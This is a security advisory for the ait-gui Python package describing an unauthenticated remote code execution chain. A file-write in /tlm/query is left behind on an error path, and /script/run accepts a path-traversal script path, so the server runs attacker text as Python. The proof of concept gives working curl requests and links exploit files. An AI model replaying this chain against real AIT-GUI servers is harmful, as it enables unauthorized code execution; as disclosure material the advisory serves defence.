---
id: "ghsa-jrjx-9jjw-747m"
title: "GHSA-jrjx-9jjw-747m: AIT-GUI route chain allows unauthenticated Python execution in server process"
aliases:
  - "GHSA-jrjx-9jjw-747m"
  - "CVE-2026-77309"
order: 79738879
ghsa:
  id: "GHSA-jrjx-9jjw-747m"
  severity: "HIGH"
  published: "2026-11-20T23:36:41Z"
  modified: "2026-11-20T23:36:41Z"
  ecosystems:
    - "PyPI"
  packages:
    - "ait-gui"
  cwes:
    - "CWE-22"
    - "CWE-459"
---

# GHSA-jrjx-9jjw-747m: AIT-GUI route chain allows unauthenticated Python execution in server process

| Field | Value |
| --- | --- |
| Advisory | GHSA-jrjx-9jjw-747m |
| Aliases | CVE-2026-77309 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-22](https://cwe.mitre.org/data/definitions/22.html), [CWE-459](https://cwe.mitre.org/data/definitions/459.html) |
| Published | 2026-11-20T23:36:41Z |
| Modified | 2026-11-20T23:36:41Z |
| Reviewed by GitHub | 2026-11-20T23:36:41Z |
| Published by NVD | 2026-11-20T18:18:55Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | ait-gui | introduced 1.0.0, fixed 2.5.1 | \<= 2.5.0 |

## Details

#### Summary
A security issue exists where unauthenticated callers can instruct the AIT-GUI server to execute arbitrary Python scripts. The attack vector involves obtaining a session cookie through GET /, followed by a malicious POST /script/run request containing an absolute file path that bypasses the configured script directory restrictions.

##### Patches
* 2.5.1

##### Impact
This vulnerability allows unauthenticated remote code execution on the AIT-GUI server. Any attacker with network access can execute arbitrary Python code with daemon privileges.

#### Details
_Chain:_
1. `POST /tlm/query` writes the user-controlled `fields` value into `fields_in.txt` under the AIT-GUI static directory.
   *  If the supplied `dataDir` has no `.pcap` files, the route returns the expected `400 Bad Request` before deleting that file.
2. `POST /script/run` accepts `scriptPath=../static/fields_in.txt`.
   * AIT-GUI reads that file and runs it as Python.

_Relevant code:_
- `ait/gui/__init__.py:930,935,942-944`: `/tlm/query` writes `fields` to `fields_in.txt`.
- `ait/gui/__init__.py:952-958,978`: the no-PCAP error path aborts before cleanup.
- `ait/gui/__init__.py:1130-1136`: `/script/run` joins `scriptPath` with `ScriptRoot` and only checks that the path exists.
- `ait/gui/__init__.py:1186-1191`: the selected file is read and executed as Python.
- `ait/gui/__init__.py:1105-1108`: nearby `/scripts/load/<name>` has a path containment check, but `/script/run` does not.

##### Fix Information
Restricted script execution paths and avoided using static temp files.

#### PoC
1. `POST /tlm/query` writes the user-controlled `fields` value into `fields_in.txt` under the AIT-GUI static directory.
   *  If the supplied `dataDir` has no `.pcap` files, the route returns the expected `400 Bad Request` before deleting that file.
```
# Remove file to ensure nothing exists
AIT-GUI % rm <path>/fields_in.txt

# With server started, send POST request to /tlm/query endpoint
AIT-GUI % curl -X POST http://localhost:8080/tlm/query \  -d "dataDir=<path>" \     
  -d "timeField=time" \
  -d "packet=CCSDS_HEADER" \
  -d "fields=field1,field2,field3" \
  -d "startTime=2026-07-01T00:00:00" \
  -d "endTime=2026-07-10T00:00:00" \
  -o query_out.csv
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100   925  100   782  100   143  34798   6363 --:--:-- --:--:-- --:--:-- 42045

# AIT-server log verify that PCAP file cannot be found:
2026-07-10T11:46:37.873 | ERROR    | Unable to locate PCAP files for query given data directory <path>

# Verify file is created and not cleaned up
AIT-GUI % cat <path>/fields_in.txt
field1
field2
field3
```
2. `POST /script/run` accepts `scriptPath=../static/fields_in.txt`.
   * AIT-GUI reads that file and runs it as Python.

```
# Generate session cookie
curl -c cookies.txt -v http://localhost:8080/ -o /dev/null

# Execute example script which currently exists in configured scripts.directory in config.yaml
(venv) AIT-GUI-ghsa-jrjx-9jjw-747m % cat config.yaml | grep script
    script:
        directory: ./scripts

(venv) AIT-GUI-ghsa-jrjx-9jjw-747m % ls scripts
example_script.py

# Create exploit script "exploit.py" outside of configured location
(venv) scripts % ls ../exploit.py 
../exploit.py

# Perform request to example_script.py. This script prints 'correct'
(venv) AIT-GUI-ghsa-jrjx-9jjw-747m % curl -X POST http://localhost:8080/script/run -d "scriptPath=example_script.py" -b cookies.txt

# Perform request to exploit.py, which exists outside of configured location. This script prints 'exploited'
(venv) AIT-GUI-ghsa-jrjx-9jjw-747m % curl -X POST http://localhost:8080/script/run -d "scriptPath=../exploit.py" -b cookies.txt  

# Verify in server logs that correct and exploit print
2026-07-10T13:46:41.441 | INFO     | Starting broker...
correct
...
exploited

```

#### Additional Notes

- Python code execution in the AIT-GUI server process.
- The demo is localhost only (`127.0.0.1`) and proves the issue against AIT-GUI `2.5.0`. 
- The tested AIT-GUI source binds the web server to `0.0.0.0`, so in a deployment where another host can reach the AIT-GUI HTTP port, this becomes code execution from that network position.
- No login credentials or privileged account were required in the tested flow. The PoC only used the normal `sid` cookie created by `GET /`. In my local demo, the payload ran as my normal user (`uid=1000`), not root.
- [ait_gui_tlm_query_script_run_rce_live_server.py](https://github.com/user-attachments/files/29583858/ait_gui_tlm_query_script_run_rce_live_server.py)
- [ait-gui-tlm-query-script-run-rce.patch](https://github.com/user-attachments/files/29583552/ait-gui-tlm-query-script-run-rce.patch)
- https://github.com/user-attachments/assets/a188aaa3-783a-4bb0-ab9a-6541f939a26a

## References

- WEB: <https://github.com/NASA-AMMOS/AIT-GUI/security/advisories/GHSA-jrjx-9jjw-747m>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-77309>
- WEB: <https://github.com/NASA-AMMOS/AIT-GUI/commit/beb8fc0813eded89f985d3eb9a73535dd327726d>
- PACKAGE: <https://github.com/NASA-AMMOS/AIT-GUI>
- WEB: <https://github.com/NASA-AMMOS/AIT-GUI/blob/2.5.1/CHANGELOG.md>
- WEB: <https://github.com/NASA-AMMOS/AIT-GUI/releases/tag/2.5.1>
